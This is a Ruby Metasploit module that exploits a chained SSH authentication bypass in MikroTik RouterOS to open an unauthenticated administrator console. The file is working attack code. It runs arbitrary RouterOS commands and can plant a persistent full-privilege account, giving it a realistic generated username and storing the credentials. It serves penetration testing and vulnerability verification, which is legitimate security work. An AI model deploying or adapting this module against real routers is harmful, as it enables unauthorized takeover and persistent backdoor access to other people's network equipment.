# frozen_string_literal: true

##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

require 'msf/core/exploit/remote/ssh/mikrotrick'

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::SSH
  include Msf::Auxiliary::Report
  prepend Msf::Exploit::Remote::AutoCheck

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'MikroTik RouterOS MikroTrick SSH Authentication Bypass',
        'Description' => %q{
          This module chains a pre-authentication SSH rekey state error with
          a crafted-username privilege escalation to open a full-administrator
          RouterOS console without credentials. It can execute native RouterOS
          commands or create a persistent full-privilege account. RouterOS
          6.49.21, 7.23.4, 7.24.2, and 7.25beta3 contain the fixes. The check
          executes a read-only RouterOS command through the exploited console.
          The account-creation action leaves the requested account on the router.
        },
        'Author' => [
          'CERT Polska', # Vulnerability discovery and disclosure
          'DigiProSec', # Public exploit and protocol research
          'tmoose' # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-67279'],
          ['CVE', '2026-86060'],
          ['URL', 'https://mikrotik.com/supportsec/september-2026-vulnerability/'],
          ['URL', 'https://cert.pl/en/posts/2026/09/vulnerabilities-in-mikrotik-routeros-actively-exploited/'],
          ['URL', 'https://github.com/digiprosec/MicroTrick/blob/c6791b243ad89902ee270f9a96cfcb04bea9d432/poc_mikrotrick.py']
        ],
        'DisclosureDate' => '2026-09-03',
        'Actions' => [
          ['Execute', { 'Description' => 'Execute a native RouterOS command' }],
          ['AddUser', { 'Description' => 'Create a full-privilege RouterOS account' }]
        ],
        'DefaultAction' => 'Execute',
        'DefaultOptions' => { 'SSH_TIMEOUT' => 20 },
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'SideEffects' => [IOC_IN_LOGS, CONFIG_CHANGES],
          'Reliability' => [REPEATABLE_SESSION]
        }
      )
    )

    register_options([
      OptString.new('CMD', [true, 'Native, single-line RouterOS command or script', '/system resource print without-paging'], conditions: %w[ACTION == Execute]),
      OptString.new('NEW_USERNAME', [false, 'Account to create; a realistic username is generated when unset'], conditions: %w[ACTION == AddUser]),
      OptString.new('NEW_PASSWORD', [false, 'Password for the new account; a random password is generated when unset'], conditions: %w[ACTION == AddUser])
    ])
  end

  def validate
    super
    errors = {}
    errors['SSH_TIMEOUT'] = 'Must be greater than zero' unless datastore['SSH_TIMEOUT'].to_i.positive?
    if action.name == 'Execute' && datastore['CMD'].to_s.match?(/[\x00\r\n]/)
      errors['CMD'] = 'Use a single line with semicolons between RouterOS commands'
    end
    raise Msf::OptionValidateError, errors unless errors.empty?
  end

  def check
    return Exploit::CheckCode::Unknown('SSH_TIMEOUT must be greater than zero') unless datastore['SSH_TIMEOUT'].to_i.positive?

    close_console
    establish_console
    Exploit::CheckCode::Vulnerable("Executed a RouterOS command without authentication; version #{@routeros_version}")
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::Rejected => e
    close_console
    Exploit::CheckCode::Safe(e.message)
  rescue Net::SSH::Exception, Rex::ConnectionError, Timeout::Error, IOError, SystemCallError => e
    elog('MikroTrick vulnerability check failed', error: e)
    close_console
    Exploit::CheckCode::Unknown("Could not establish the RouterOS console: #{e.message}")
  end

  def run
    fail_with(Failure::BadConfig, 'SSH_TIMEOUT must be greater than zero') unless datastore['SSH_TIMEOUT'].to_i.positive?
    establish_console unless @console && @console_target == console_target
    case action.name
    when 'Execute'
      output = @console.execute(datastore['CMD'])
      print_good("RouterOS command completed#{output.empty? ? ' without output' : ":\n#{output}"}")
    when 'AddUser'
      add_user
    end
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::Rejected => e
    fail_with(Failure::NotVulnerable, "The RouterOS SSH exploit was rejected: #{e.message}")
  rescue Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply => e
    fail_with(Failure::UnexpectedReply, "The RouterOS console returned unexpected output: #{e.message}")
  rescue Timeout::Error => e
    elog('MikroTrick operation timed out', error: e)
    fail_with(Failure::TimeoutExpired, 'The RouterOS SSH operation timed out; increase SSH_TIMEOUT if needed')
  rescue Net::SSH::Exception, Rex::ConnectionError, IOError, SystemCallError => e
    elog('MikroTrick SSH operation failed', error: e)
    fail_with(Failure::Unreachable, "The RouterOS SSH operation failed: #{e.message}")
  ensure
    close_console
  end

  def cleanup
    close_console
    super
  end

  def establish_console
    close_console
    @console = Msf::Exploit::Remote::SSH::Mikrotrick.new(rhost, options: ssh_options, timeout: datastore['SSH_TIMEOUT'].to_i)
    @console.connect!
    marker = Rex::Text.rand_text_alpha(18)
    output = @console.execute(":put (#{ros_quote(marker)} . [/system resource get version] . #{ros_quote(marker)})")
    version = output.lines.map(&:strip).filter_map { |line| line[/\A#{marker}([0-9]+\.[0-9]+(?:\.[0-9]+)?(?:(?:beta|rc)[0-9]+)?)(?: [^\r\n]*)?#{marker}\z/, 1] }.first
    raise Msf::Exploit::Remote::SSH::Mikrotrick::UnexpectedReply, 'The read-only version command returned no marked version' unless version

    @routeros_version = Rex::Version.new(version)
    @console_target = console_target
    report_service(host: rhost, port: rport, proto: 'tcp', name: 'ssh', info: "MikroTik RouterOS #{@routeros_version}")
    report_vuln(host: rhost, port: rport, proto: 'tcp', name: name, refs: references, info: "Unauthenticated RouterOS #{@routeros_version} command execution")
  end

  def ssh_options
    options = ssh_client_defaults.merge(port: rport)
    options[:verbose] = :debug if datastore['SSH_DEBUG']
    options
  end

  def console_target
    [rhost, rport, datastore['SSH_TIMEOUT']]
  end

  def ros_quote(value)
    Msf::Exploit::Remote::SSH::Mikrotrick.quote(value)
  end

  def add_user
    username = datastore['NEW_USERNAME'].presence || Faker::Internet.username(specifier: 8..16)
    password = datastore['NEW_PASSWORD'].presence || Rex::Text.rand_text_alphanumeric(24)
    marker = Rex::Text.rand_text_alpha(18)
    created = "#{marker}created"
    exists = "#{marker}exists"
    command = ":if ([:len [/user find where name=#{ros_quote(username)}]] != 0) do={:put #{ros_quote(exists)}} else={/user add name=#{ros_quote(username)} group=full password=#{ros_quote(password)}; :put #{ros_quote(created)}}"
    output = @console.execute(command).lines.map(&:strip)
    fail_with(Failure::BadConfig, "The RouterOS account #{username.inspect} already exists; select another NEW_USERNAME") if output.include?(exists)
    fail_with(Failure::UnexpectedReply, 'RouterOS did not confirm account creation') unless output.include?(created)

    store_valid_credential(
      user: username,
      private: password,
      proof: "Created RouterOS full-group account through MikroTrick on #{@routeros_version}",
      service_data: { address: rhost, port: rport, service_name: 'ssh', protocol: 'tcp', origin_type: :service }
    )
    print_good("Created full-privilege RouterOS account #{username.inspect} with password #{password.inspect}")
    print_status("Remove it when finished with: /user remove [find where name=#{ros_quote(username)}]")
  end

  def close_console
    console = @console
    @console = nil
    @console_target = nil
    console&.close
  rescue Net::SSH::Exception, Rex::ConnectionError, IOError, SystemCallError => e
    elog('Closing the MikroTrick SSH console failed', error: e)
    vprint_warning("Could not close the RouterOS SSH console: #{e.message}")
  end
end
